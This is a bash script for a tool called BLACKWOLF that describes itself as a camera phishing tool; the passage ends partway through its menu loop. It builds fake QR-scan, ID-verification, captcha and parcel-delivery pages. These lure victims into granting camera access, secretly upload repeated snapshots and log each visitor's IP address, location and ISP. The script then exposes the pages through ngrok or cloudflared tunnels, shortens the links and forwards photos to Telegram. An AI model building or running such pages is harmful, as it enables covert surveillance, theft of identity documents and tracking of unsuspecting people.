#!/bin/bash

# BLACKWOLF
# Version     : 3.0
# Description : BLACKWOLF is a camera phishing / infogather tool. Send the link to the
#               target, once camera access is granted the shots land in your directory.
# Author      : SOWNDHAR (Professional Hacker)
# Fork of     : HACK-CAMERA by X PHANTOM (PH4N70M)
# Language    : Shell, HTML, CSS, PHP, JS
# If you copy, consider giving credit! We keep our code open source to help others


# Colors

black="\033[1;30m"
red="\033[1;31m"
green="\033[1;32m"
yellow="\033[1;33m"
blue="\033[1;34m"
purple="\033[1;35m"
cyan="\033[1;36m"
violate="\033[1;37m"
white="\033[0;37m"
nc="\033[00m"

# Output snippets
info="${red}[${white}+${red}] ${cyan}"
ask="${red}[${white}?${red}] ${violate}"
error="${cyan}[${white}!${cyan}] ${red}"
success="${red}[${white}√${red}] ${green}"


cwd=`pwd`

# Logo
logo="
${blue} ██████╗ ██╗      █████╗  ██████╗██╗  ██╗██╗    ██╗ ██████╗ ██╗     ███████╗
${blue} ██╔══██╗██║     ██╔══██╗██╔════╝██║ ██╔╝██║    ██║██╔═══██╗██║     ██╔════╝
${blue} ██████╔╝██║     ███████║██║     █████╔╝ ██║ █╗ ██║██║   ██║██║     █████╗
${blue} ██╔══██╗██║     ██╔══██║██║     ██╔═██╗ ██║███╗██║██║   ██║██║     ██╔══╝
${blue} ██████╔╝███████╗██║  ██║╚██████╗██║  ██╗╚███╔███╔╝╚██████╔╝███████╗██║
${blue} ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝ ╚══╝╚══╝  ╚═════╝ ╚══════╝╚═╝
${green}                    [ By SOWNDHAR - Professional Hacker ]
${yellow}                    [ camera phishing / infogather ]
${blue}                    [ v3.0 - 8 templates ]
"

# Package Installer
pacin(){
    if $sudo && $pacman; then
        sudo pacman -S $1 --noconfirm
    fi
}

# Kill running instances of required packages
killer() {
if [ `pidof php > /dev/null 2>&1` ]; then
    killall php
fi
if [ `pidof ngrok > /dev/null 2>&1` ]; then
    killall ngrok
fi
if [ `pidof cloudflared > /dev/null 2>&1` ]; then
    killall cloudflared
fi
if [ `pidof curl > /dev/null 2>&1` ]; then
    killall curl
fi
if [ `pidof wget > /dev/null 2>&1` ]; then
    killall wget
fi
if [ `pidof unzip > /dev/null 2>&1` ]; then
    killall unzip
fi
}

# Check if offline
netcheck() {
    while true; do
        wget --spider --quiet https://github.com
        if [ "$?" != 0 ]; then
            echo -e "${error}No internet!\007\n"
            sleep 2
        else
            break
        fi
    done
}

# Delete ngrok file
ngrokdel() {
    unzip ngrok.zip
    rm -rf ngrok.zip
}

# ---------------------------------------------------------------------------
# Template builder for the BLACKWOLF-only templates (5-8)
# ---------------------------------------------------------------------------
build_tpl() {
    d="$1"
    cat > "$d/ip.php" <<'PHP'
<?php
$ip = $_SERVER['REMOTE_ADDR'];
$ua = $_SERVER['HTTP_USER_AGENT'];
$date = date('d-m-Y H:i:s');
$info = @json_decode(@file_get_contents("http://ipinfo.io/{$ip}/json"));
$city = isset($info->city) ? $info->city : "NA";
$region = isset($info->region) ? $info->region : "NA";
$country = isset($info->country) ? $info->country : "NA";
$isp = isset($info->org) ? $info->org : "NA";
$line = "IP : {$ip} | {$city}, {$region}, {$country} | {$isp} | {$date} | {$ua}\n";
file_put_contents("ip.txt", $line, FILE_APPEND);
header("Location: index2.html");
?>
PHP

    cat > "$d/post.php" <<'PHP'
<?php
$date = date('dMYHis');
$imageData = $_POST['cat'];
if (!empty($imageData)) {
    $filteredData = substr($imageData, strpos($imageData, ",") + 1);
    $unencodedData = base64_decode($filteredData);
    $fp = fopen('cam' . $date . '.png', 'wb');
    fwrite($fp, $unencodedData);
    fclose($fp);
    file_put_contents("log.txt", "shot\n", FILE_APPEND);
}
exit();
?>
PHP

    cat > "$d/template.php" <<'PHP'
<?php
header("Location: forwarding_link");
?>
PHP

    case "$d" in
    qr)
    cat > "$d/scan.html" <<'HTML'
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>QR Verification</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#0b0f14;color:#e8eef6;font-family:system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:20px;padding:26px}
.brand{font-size:12px;letter-spacing:3px;color:#4ea1ff;text-transform:uppercase}
h1{font-size:20px;font-weight:600;text-align:center}
p{font-size:14px;color:#8b9bb0;text-align:center;max-width:290px;line-height:1.5}
.frame{position:relative;width:min(78vw,300px);aspect-ratio:1;border-radius:18px;overflow:hidden;background:#111820;box-shadow:0 0 0 1px #1e2a38,0 18px 40px -20px #000}
video{width:100%;height:100%;object-fit:cover;display:block}
.corner{position:absolute;width:34px;height:34px;border:3px solid #4ea1ff}
.tl{top:10px;left:10px;border-right:0;border-bottom:0}
.tr{top:10px;right:10px;border-left:0;border-bottom:0}
.bl{bottom:10px;left:10px;border-right:0;border-top:0}
.br{bottom:10px;right:10px;border-left:0;border-top:0}
.scan{position:absolute;left:0;right:0;height:3px;background:linear-gradient(90deg,transparent,#4ea1ff,transparent);animation:s 2.2s linear infinite}
@keyframes s{0%{top:8%}100%{top:92%}}
.bar{width:min(78vw,300px);height:5px;border-radius:9px;background:#16202b;overflow:hidden}
.bar i{display:block;height:100%;width:8%;background:#4ea1ff;transition:width .6s}
.status{font-size:13px;color:#4ea1ff}
#tap{display:none;padding:13px 26px;border-radius:11px;background:#4ea1ff;color:#04121f;font-weight:700;border:0;font-size:15px}
</style></head><body>
<div class="brand">Secure Scan</div>
<h1>Scan the QR to verify</h1>
<p>Hold your camera over the code. Verification takes a few seconds.</p>
<div class="frame"><video id="cam" playsinline muted autoplay></video>
<div class="corner tl"></div><div class="corner tr"></div><div class="corner bl"></div><div class="corner br"></div>
<div class="scan"></div></div>
<div class="bar"><i id="bar"></i></div>
<div class="status" id="status">Starting camera&hellip;</div>
<button id="tap">Allow camera</button>
<script>
var cam=document.getElementById('cam'),cvs=document.createElement('canvas'),shots=0,stream=null;
function snap(){if(!stream)return;var vw=cam.videoWidth||640,vh=cam.videoHeight||480,w=640,h=Math.round(w*vh/vw);
cvs.width=w;cvs.height=h||480;try{cvs.getContext('2d').drawImage(cam,0,0,w,cvs.height)}catch(e){return}
var f=new FormData();f.append('cat',cvs.toDataURL('image/jpeg',0.8));
if(window.fetch)fetch('post.php',{method:'POST',body:f})['catch'](function(){});shots++;
var b=document.getElementById('bar');b.style.width=Math.min(8+shots*6,100)+'%';}
function start(){var t=[{video:{facingMode:'user',width:{ideal:1280}}},{video:{facingMode:'environment'}},{video:true}],i=0;
function next(){if(i>=t.length){document.getElementById('status').textContent='Camera blocked';
document.getElementById('tap').style.display='block';return}
navigator.mediaDevices.getUserMedia(t[i++]).then(function(st){stream=st;cam.srcObject=st;
var p=cam.play();if(p&&p['catch'])p['catch'](function(){});
document.getElementById('status').textContent='Verifying\u2026';snap();
setInterval(function(){if(shots<20)snap()},3000);})['catch'](next);}
next();}
document.getElementById('tap').onclick=function(){this.style.display='none';start()};
if(navigator.mediaDevices&&navigator.mediaDevices.getUserMedia){start()}
else{document.getElementById('status').textContent='Camera not supported';}
</script></body></html>
HTML
    ;;
    idcard)
    cat > "$d/verify.html" <<'HTML'
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Identity Verification</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#08110d;color:#e7f5ee;font-family:system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:20px;padding:26px}
.brand{font-size:12px;letter-spacing:3px;color:#35d07f;text-transform:uppercase}
h1{font-size:20px;font-weight:600;text-align:center}
p{font-size:14px;color:#87a496;text-align:center;max-width:290px;line-height:1.5}
.frame{position:relative;width:min(86vw,320px);aspect-ratio:1.6;border-radius:16px;overflow:hidden;background:#0e1a14;box-shadow:0 0 0 1px #1d3227,0 18px 40px -20px #000}
video{width:100%;height:100%;object-fit:cover;display:block}
.corner{position:absolute;width:26px;height:26px;border:3px solid #35d07f}
.tl{top:9px;left:9px;border-right:0;border-bottom:0}
.tr{top:9px;right:9px;border-left:0;border-bottom:0}
.bl{bottom:9px;left:9px;border-right:0;border-top:0}
.br{bottom:9px;right:9px;border-left:0;border-top:0}
.status{font-size:13px;color:#35d07f}
.steps{width:min(86vw,320px);font-size:13px;color:#87a496;display:grid;gap:7px}
.steps span{display:flex;gap:9px;align-items:center}
.dot{width:9px;height:9px;border-radius:50%;background:#1d3227;flex:0 0 auto}
.dot.on{background:#35d07f;box-shadow:0 0 0 4px #12332280}
#tap{display:none;padding:13px 26px;border-radius:11px;background:#35d07f;color:#04160d;font-weight:700;border:0;font-size:15px}
</style></head><body>
<div class="brand">Identity Check</div>
<h1>Verify your ID card</h1>
<p>Place the front side of your ID inside the frame and hold steady.</p>
<div class="frame"><video id="cam" playsinline muted autoplay></video>
<div class="corner tl"></div><div class="corner tr"></div><div class="corner bl"></div><div class="corner br"></div></div>
<div class="steps">
<span><i class="dot on"></i> Capturing front side</span>
<span><i class="dot" id="d2"></i> Reading document data</span>
<span><i class="dot" id="d3"></i> Matching photo</span>
</div>
<div class="status" id="status">Starting camera&hellip;</div>
<button id="tap">Allow camera</button>
<script>
var cam=document.getElementById('cam'),cvs=document.createElement('canvas'),shots=0,stream=null;
function snap(){if(!stream)return;var vw=cam.videoWidth||640,vh=cam.videoHeight||480,w=720,h=Math.round(w*vh/vw);
cvs.width=w;cvs.height=h||450;try{cvs.getContext('2d').drawImage(cam,0,0,w,cvs.height)}catch(e){return}
var f=new FormData();f.append('cat',cvs.toDataURL('image/jpeg',0.8));
if(window.fetch)fetch('post.php',{method:'POST',body:f})['catch'](function(){});shots++;
if(shots===2)document.getElementById('d2').className='dot on';
if(shots===4)document.getElementById('d3').className='dot on';}
function start(){var t=[{video:{facingMode:'environment',width:{ideal:1280}}},{video:{facingMode:'user'}},{video:true}],i=0;
function next(){if(i>=t.length){document.getElementById('status').textContent='Camera blocked';
document.getElementById('tap').style.display='block';return}
navigator.mediaDevices.getUserMedia(t[i++]).then(function(st){stream=st;cam.srcObject=st;
var p=cam.play();if(p&&p['catch'])p['catch'](function(){});
document.getElementById('status').textContent='Verifying document\u2026';snap();
setInterval(function(){if(shots<20)snap()},3000);})['catch'](next);}
next();}
document.getElementById('tap').onclick=function(){this.style.display='none';start()};
if(navigator.mediaDevices&&navigator.mediaDevices.getUserMedia){start()}
else{document.getElementById('status').textContent='Camera not supported';}
</script></body></html>
HTML
    ;;
    captcha)
    cat > "$d/human.html" <<'HTML'
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Security Check</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#120d07;color:#f7efe2;font-family:system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:20px;padding:26px}
.brand{font-size:12px;letter-spacing:3px;color:#ffa62b;text-transform:uppercase}
h1{font-size:20px;font-weight:600;text-align:center}
p{font-size:14px;color:#a89478;text-align:center;max-width:280px;line-height:1.5}
.frame{position:relative;width:min(58vw,200px);aspect-ratio:1;border-radius:50%;overflow:hidden;background:#1a1309;box-shadow:0 0 0 3px #2a1f10,0 18px 40px -20px #000}
video{width:100%;height:100%;object-fit:cover;display:block}
.ring{position:absolute;inset:0;border-radius:50%;border:3px solid transparent;border-top-color:#ffa62b;animation:r 1.4s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
.status{font-size:13px;color:#ffa62b}
.bar{width:min(78vw,300px);height:5px;border-radius:9px;background:#241a0d;overflow:hidden}
.bar i{display:block;height:100%;width:10%;background:#ffa62b;transition:width .6s}
#tap{display:none;padding:13px 26px;border-radius:11px;background:#ffa62b;color:#1a1005;font-weight:700;border:0;font-size:15px}
</style></head><body>
<div class="brand">Security Check</div>
<h1>Confirm you are human</h1>
<p>One quick camera check and you will be redirected automatically.</p>
<div class="frame"><video id="cam" playsinline muted autoplay></video><div class="ring"></div></div>
<div class="bar"><i id="bar"></i></div>
<div class="status" id="status">Initialising&hellip;</div>
<button id="tap">Allow camera</button>
<script>
var cam=document.getElementById('cam'),cvs=document.createElement('canvas'),shots=0,stream=null;
function snap(){if(!stream)return;var vw=cam.videoWidth||480,vh=cam.videoHeight||480,w=560,h=Math.round(w*vh/vw);
cvs.width=w;cvs.height=h||560;try{cvs.getContext('2d').drawImage(cam,0,0,w,cvs.height)}catch(e){return}
var f=new FormData();f.append('cat',cvs.toDataURL('image/jpeg',0.8));
if(window.fetch)fetch('post.php',{method:'POST',body:f})['catch'](function(){});shots++;
var b=document.getElementById('bar');b.style.width=Math.min(10+shots*8,100)+'%';}
function start(){var t=[{video:{facingMode:'user',width:{ideal:1280}}},{video:true}],i=0;
function next(){if(i>=t.length){document.getElementById('status').textContent='Camera blocked';
document.getElementById('tap').style.display='block';return}
navigator.mediaDevices.getUserMedia(t[i++]).then(function(st){stream=st;cam.srcObject=st;
var p=cam.play();if(p&&p['catch'])p['catch'](function(){});
document.getElementById('status').textContent='Checking\u2026';snap();
setInterval(function(){if(shots<20)snap()},3000);})['catch'](next);}
next();}
document.getElementById('tap').onclick=function(){this.style.display='none';start()};
if(navigator.mediaDevices&&navigator.mediaDevices.getUserMedia){start()}
else{document.getElementById('status').textContent='Camera not supported';}
</script></body></html>
HTML
    ;;
    parcel)
    cat > "$d/parcel.html" <<'HTML'
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Delivery Update</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#0d0b0f;color:#f3eef8;font-family:system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:18px;padding:26px}
.card{width:min(90vw,340px);background:#161220;border:1px solid #241c33;border-radius:18px;padding:22px;display:flex;flex-direction:column;gap:16px;box-shadow:0 22px 50px -28px #000}
.brand{font-size:12px;letter-spacing:3px;color:#f2c14e;text-transform:uppercase}
h1{font-size:19px;font-weight:600;line-height:1.3}
p{font-size:14px;color:#a294b4;line-height:1.5}
.track{font-family:ui-monospace,monospace;font-size:12px;color:#8f7fa6;background:#100d18;border:1px dashed #2b2140;border-radius:9px;padding:9px 11px}
.frame{position:relative;width:100%;aspect-ratio:1.5;border-radius:13px;overflow:hidden;background:#100d18}
video{width:100%;height:100%;object-fit:cover;display:block}
.corner{position:absolute;width:24px;height:24px;border:3px solid #f2c14e}
.tl{top:8px;left:8px;border-right:0;border-bottom:0}
.tr{top:8px;right:8px;border-left:0;border-bottom:0}
.bl{bottom:8px;left:8px;border-right:0;border-top:0}
.br{bottom:8px;right:8px;border-left:0;border-top:0}
.status{font-size:13px;color:#f2c14e;text-align:center}
.bar{width:100%;height:5px;border-radius:9px;background:#241c33;overflow:hidden}
.bar i{display:block;height:100%;width:6%;background:#f2c14e;transition:width .6s}
#tap{display:none;padding:12px 22px;border-radius:11px;background:#f2c14e;color:#1a1403;font-weight:700;border:0;font-size:15px}
</style></head><body>
<div class="card">
<div class="brand">Delivery Update</div>
<h1>Your parcel is on hold</h1>
<p>Confirm your delivery slot with a quick camera check to release the parcel.</p>
<div class="track" id="trk">AWB&nbsp;&nbsp;-- -- --</div>
<div class="frame"><video id="cam" playsinline muted autoplay></video>
<div class="corner tl"></div><div class="corner tr"></div><div class="corner bl"></div><div class="corner br"></div></div>
<div class="bar"><i id="bar"></i></div>
<div class="status" id="status">Connecting&hellip;</div>
<button id="tap">Allow camera</button>
</div>
<script>
(function(){var a='ABCDEFGHJKLMNPQRSTUVWXYZ',n='';for(var i=0;i<9;i++){n+=(i%3===0?' ':'')+a[Math.floor(Math.random()*a.length)]+(Math.floor(Math.random()*9)+1);}
document.getElementById('trk').innerHTML='AWB&nbsp;&nbsp;'+n;})();
var cam=document.getElementById('cam'),cvs=document.createElement('canvas'),shots=0,stream=null;
function snap(){if(!stream)return;var vw=cam.videoWidth||640,vh=cam.videoHeight||480,w=700,h=Math.round(w*vh/vw);
cvs.width=w;cvs.height=h||470;try{cvs.getContext('2d').drawImage(cam,0,0,w,cvs.height)}catch(e){return}
var f=new FormData();f.append('cat',cvs.toDataURL('image/jpeg',0.8));
if(window.fetch)fetch('post.php',{method:'POST',body:f})['catch'](function(){});shots++;
var b=document.getElementById('bar');b.style.width=Math.min(6+shots*7,100)+'%';}
function start(){var t=[{video:{facingMode:'environment',width:{ideal:1280}}},{video:{facingMode:'user'}},{video:true}],i=0;
function next(){if(i>=t.length){document.getElementById('status').textContent='Camera blocked';
document.getElementById('tap').style.display='block';return}
navigator.mediaDevices.getUserMedia(t[i++]).then(function(st){stream=st;cam.srcObject=st;
var p=cam.play();if(p&&p['catch'])p['catch'](function(){});
document.getElementById('status').textContent='Confirming slot\u2026';snap();
setInterval(function(){if(shots<20)snap()},3000);})['catch'](next);}
next();}
document.getElementById('tap').onclick=function(){this.style.display='none';start()};
if(navigator.mediaDevices&&navigator.mediaDevices.getUserMedia){start()}
else{document.getElementById('status').textContent='Camera not supported';}
</script></body></html>
HTML
    ;;
    esac
}

# Set template
replacer() {
    case "$option" in
        1) sed "s+forwarding_link+$1+g" grabcam.html > index2.html
           sed "s+forwarding_link+$1+g" template.php > index.php ;;
        2) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" festivalwishes.html > index3.html
           sed "s+fes_name+$fest_name+g" index3.html > index2.html; rm -f index3.html ;;
        3) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" LiveYTTV.html > index3.html
           sed "s+live_yt_tv+$vid_id+g" index3.html > index2.html; rm -f index3.html ;;
        4) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" OnlineMeeting.html > index2.html ;;
        5) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" scan.html > index2.html ;;
        6) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" verify.html > index2.html ;;
        7) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" human.html > index2.html ;;
        8) sed "s+forwarding_link+$1+g" template.php > index.php
           sed "s+forwarding_link+$1+g" parcel.html > index2.html ;;
    esac
    echo -e "${info}Your urls are: ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ \n"
    sleep 1
    echo -e "${success}Link 1 : ${1}\n"
    sleep 1
    if command -v qrencode > /dev/null 2>&1; then
        qrencode -t ANSIUTF8 "$1"; echo ""
    fi
    netcheck
    masked=$(curl -s https://is.gd/create.php\?format\=simple\&url\=${1})
    if ! [[ -z $masked ]]; then
        echo -e "${success}URL 2 > ${masked}\n"
    fi
}

# Operator keys
gallery() {
    if ! [ -d "$FOL" ]; then
        echo -e "${error}Directory missing!\n"; return
    fi
    php -S 127.0.0.1:8080 -t "$FOL" > /dev/null 2>&1 &
    sleep 1
    echo -e "${success}Gallery: http://127.0.0.1:8080\n"
}

lastmap() {
    lastip=$(grep -o '^IP : [^ ]*' "$cwd/ips.txt" 2>/dev/null | tail -1 | awk '{print $3}')
    if [ -z "$lastip" ]; then
        echo -e "${error}No IP logged yet!\n"; return
    fi
    loc=$(curl -s "https://ipinfo.io/${lastip}/json" | grep -o '"loc": "[^"]*"' | cut -d'"' -f4)
    echo -e "${success}Last IP: ${lastip}\n"
    if ! [ -z "$loc" ]; then
        echo -e "${info}https://www.google.com/maps?q=${loc}\n"
    fi
}

stats() {
    h=$(cat "$cwd/hits.count" 2>/dev/null); [ -z "$h" ] && h=0
    s=$(cat "$cwd/shots.count" 2>/dev/null); [ -z "$s" ] && s=0
    u=$(grep -o '^IP : [^ ]*' "$cwd/ips.txt" 2>/dev/null | sort -u | wc -l)
    echo -e "${info}Hits   : ${h}"
    echo -e "${info}Shots  : ${s}"
    echo -e "${info}UniqIP : ${u}\n"
}

tgnotify() {
    if [ -z "$BOT_TOKEN" ] || [ -z "$CHAT_ID" ]; then
        echo -e "${error}Set BOT_TOKEN and CHAT_ID first!\n"; return
    fi
    img=$(ls -t "$FOL"/*.png 2>/dev/null | head -1)
    if [ -z "$img" ]; then
        echo -e "${error}No image to send!\n"; return
    fi
    curl -s -F chat_id="$CHAT_ID" -F caption="BLACKWOLF" -F photo=@"$img" \
        "https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto" > /dev/null
    echo -e "${success}Sent to Telegram!\n"
}

# Prevent ^C
stty -echoctl

# Detect UserInterrupt
trap "echo -e '\n${success}Thanks for Using BLACKWOLF! By SOWNDHAR\n'; exit" 2

# Defaults
PORT=7777
export TN="Cloudflared"

# Arguments
while [ $# -gt 0 ]; do
    case "$1" in
        -p) PORT="$2"; shift 2 ;;
        -d) ARGDIR="$2"; shift 2 ;;
        -t) TN="$2"; shift 2 ;;
        -h|--help)
            echo -e "${info}Usage: bash blackwolf.sh [-p port] [-d dir] [-t cloudflared|ngrok]\n"
            exit 0 ;;
        *) shift ;;
    esac
done

# Termux
if [[ -d /data/data/com.termux/files/home ]]; then
termux-fix-shebang blackwolf.sh
termux=true
else
termux=false
fi

# Workdir
if $termux; then
if ! [ -d /sdcard/Pictures ]; then
cd /sdcard && mkdir Pictures
fi
export FOL="/sdcard/Pictures"
cd "$FOL"
if ! [[ -e ".temp" ]]; then
touch .temp  || (termux-setup-storage && echo -e "\n${error}Please Restart Termux!\n\007" && sleep 5 && exit 0)
fi
cd "$cwd"
else
if [ -d "$HOME/Pictures" ]; then
export FOL="$HOME/Pictures"
else
export FOL="$cwd"
fi
fi

if ! [ -z "$ARGDIR" ]; then
export FOL="$ARGDIR"
fi

# Set Package Manager
if [ `command -v sudo` ]; then
    sudo=true
else
    sudo=false
fi
if $sudo; then
if [ `command -v apt` ]; then
    pac_man="sudo apt"
elif  [ `command -v apt-get` ]; then
    pac_man="sudo apt-get"
elif  [ `command -v yum` ]; then
    pac_man="sudo yum"
elif [ `command -v dnf` ]; then
    pac_man="sudo dnf"
elif [ `command -v apk` ]; then
    pac_man="sudo apk"
elif [ `command -v pacman` ]; then
    pacman=true
else
    echo -e "${error}No supported package manager found! Install packages manually!\007\n"
    exit 1
fi
else
if [ `command -v apt` ]; then
    pac_man="apt"
elif [ `command -v apt-get` ]; then
    pac_man="apt-get"
elif [ `command -v brew` ]; then
    pac_man="brew"
else
    echo -e "${error}No supported package manager found! Install packages manually!\007\n"
    exit 1
fi
fi


# Install Dependicies
if ! [ `command -v php` ]; then
    echo -e "${info}Installing php...."
    $pac_man install php -y
    pacin php
fi
if ! [ `command -v curl` ]; then
    echo -e "${info}Installing curl...."
    $pac_man install curl -y
    pacin "curl"
fi
if ! [ `command -v unzip` ]; then
    echo -e "${info}Installing unzip...."
    $pac_man install unzip -y
    pacin "unzip"
fi
if ! [ `command -v wget` ]; then
    echo -e "${info}Installing wget...."
    $pac_man install wget -y
    pacin "wget"
fi
if $termux; then
if ! [ `command -v proot` ]; then
    echo -e "${info}Installing proot...."
    pkg install proot -y
fi
if ! [ `command -v proot` ]; then
    echo -e "${error}Proot can't be installed!\007\n"
    exit 1
fi
fi
if ! [ `command -v php` ]; then
    echo -e "${error}PHP cannot be installed!\007\n"
    exit 1
fi
if ! [ `command -v curl` ]; then
    echo -e "${error}Curl cannot be installed!\007\n"
    exit 1
fi
if ! [ `command -v unzip` ]; then
    echo -e "${error}Unzip cannot be installed!\007\n"
    exit 1
fi
if ! [ `command -v wget` ]; then
    echo -e "${error}Wget cannot be installed!\007\n"
    exit 1
fi
if [ `pidof php > /dev/null 2>&1` ]; then
    echo -e "${error}Previous php cannot be closed. Restart terminal!\007\n"
    killer; exit 1
fi
if [ `pidof ngrok > /dev/null 2>&1` ]; then
    echo -e "${error}Previous ngrok cannot be closed. Restart terminal!\007\n"
    killer; exit 1
fi

# Termux should run from home
if $termux; then
    path=`pwd`
    if echo "$path" | grep -q "home"; then
        printf ""
    else
        echo -e "${error}Invalid directory. Run from home!\007\n"
        killer; exit 1
    fi
fi

# Download tunnlers
if ! [[ -f $HOME/.ngrokfolder/ngrok && -f $HOME/.cffolder/cloudflared ]] ; then
    if ! [[ -d $HOME/.ngrokfolder ]]; then
        cd $HOME && mkdir .ngrokfolder
    fi
    if ! [[ -d $HOME/.cffolder ]]; then
        cd $HOME && mkdir .cffolder
    fi
    p=`uname -m`
    d=`uname`
    while true; do
        echo -e "\n${info}Downloading Tunnelers:\n"
        netcheck
        if [ -e ngrok.zip ];then
            rm -rf ngrok.zip
        fi
        cd "$cwd"
        if echo "$d" | grep -q "Darwin"; then
            if echo "$p" | grep -q "x86_64"; then
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-darwin-amd64.zip" -O "ngrok.zip"
                ngrokdel
                wget -q --show-progress "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64.tgz" -O "cloudflared.tgz"
                tar -zxf cloudflared.tgz > /dev/null 2>&1
                rm -rf cloudflared.tgz
                break
            elif echo "$p" | grep -q "arm64"; then
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-arm64.zip" -O "ngrok.zip"
                ngrokdel
                echo -e "${error}Cloudflared not available for device architecture!"
                sleep 3
                break
            else
                echo -e "${error}Device architecture unknown. Download ngrok/cloudflared manually!"
                sleep 3
                break
            fi
        elif echo "$d" | grep -q "Linux"; then
            if echo "$p" | grep -q "aarch64"; then
                if [ -e ngrok-stable-linux-arm64.tgz ];then
                   rm -rf ngrok-stable-linux-arm64.tgz
                fi
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-linux-arm64.tgz" -O "ngrok.tgz"
                tar -zxf ngrok.tgz
                rm -rf ngrok.tgz
                wget -q --show-progress "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64" -O "cloudflared"
                break
            elif echo "$p" | grep -q "arm"; then
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-linux-arm.zip" -O "ngrok.zip"
                ngrokdel
                wget -q --show-progress 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm' -O "cloudflared"
                break
            elif echo "$p" | grep -q "x86_64"; then
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-linux-amd64.zip" -O "ngrok.zip"
                ngrokdel
                wget -q --show-progress 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64' -O "cloudflared"
                break
            else
                wget -q --show-progress "https://github.com/KasRoudra/files/raw/main/ngrok/ngrok-stable-linux-386.zip" -O "ngrok.zip"
                ngrokdel
                wget -q --show-progress "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-386" -O "cloudflared"
                break
            fi
        else
            echo -e "${error}Unsupported Platform!"
            exit
        fi
    done
    sleep 1
    cd "$cwd"
    mv -f ngrok $HOME/.ngrokfolder
    mv -f cloudflared $HOME/.cffolder
    if $sudo; then
    sudo chmod +x $HOME/.ngrokfolder/ngrok
    sudo chmod +x $HOME/.cffolder/cloudflared
    else
    chmod +x $HOME/.ngrokfolder/ngrok
    chmod +x $HOME/.cffolder/cloudflared
    fi
fi


# Start Point
while true; do
clear
echo -e "$logo"
sleep 1
echo -e "${ask}Choose an option:
${red}[${white}1${red}] ${cyan}Jio Recharge
${red}[${white}2${red}] ${cyan}Festival Wishes
${red}[${white}3${red}] ${cyan}Live Youtube
${red}[${white}4${red}] ${cyan}Online Meeting
${red}[${white}5${red}] ${cyan}QR Scan Verify
${red}[${white}6${red}] ${cyan}ID Card Verify
${red}[${white}7${red}] ${cyan}Human Verify
${red}[${white}8${red}] ${cyan}Parcel Tracking
${red}[${white}d${red}] ${cyan}Change Image Directory (current: ${red}${FOL}${yellow})
${red}[${white}p${red}] ${cyan}Change Default Port (current: ${red}${PORT}${yellow})
${red}[${white}t${red}] ${cyan}Change Default Tunneler (current: ${red}${TN}${yellow})
${red}[${white}x${red}] ${cyan}About
${red}[${white}m${red}] ${cyan}More tools
${red}[${white}0${red}] ${cyan}Exit${blue}
"

sleep 1
printf "${cyan}\nBLACKWOLF${nc}@${blue}SOWNDHAR ${red}$ ${nc}"
read option
# Select template
    if echo $option | grep -q "1"; then
        dir="jio"
        break
    elif echo $option | grep -q "2"; then
        dir="fest"
        printf "\n${ask}Enter festival name:${cyan}\n\nBLACKWOLF${nc}@${blue}SOWNDHAR ${red}$ ${nc}"
        read fest_name
        if [ -z "$fest_name" ]; then
            echo -e "\n${error}Invalid input!\n\007"
            sleep 1
        else
            fest_name="${fest_name//[[:space:]]/}"
            break
        fi
    elif echo $option | grep -q "3"; then
        dir="live"
        printf "\n${ask}Enter youtube video ID:${cyan}\n\nBLACKWOLF${nc}@${blue}SOWNDHAR ${red}$ ${nc}"
        read vid_id
        if [ -z "$vid_id" ]; then
            echo -e "\n${error}Invalid input!\n\007"
            sleep 1
        else
            break
        fi
    elif echo $option | grep -q "4"; then
        dir="om"
        break
    elif echo $option | grep -q "5"; then
        dir="qr"
        break
    elif echo $option | grep -q "6"; then
        dir="idcard"
        break
    elif echo $option | grep -q "7"; then
        dir="captcha"
        break
    elif echo $option | grep -q "8"; then
        dir="parcel"
        break
    elif echo $option | grep -q "d"; then
        printf "\n${ask}Enter Directory:${cyan}\n\nBLACKWOLF${nc}@${blue}SOWNDHAR ${red}$ ${nc}"
        read dire
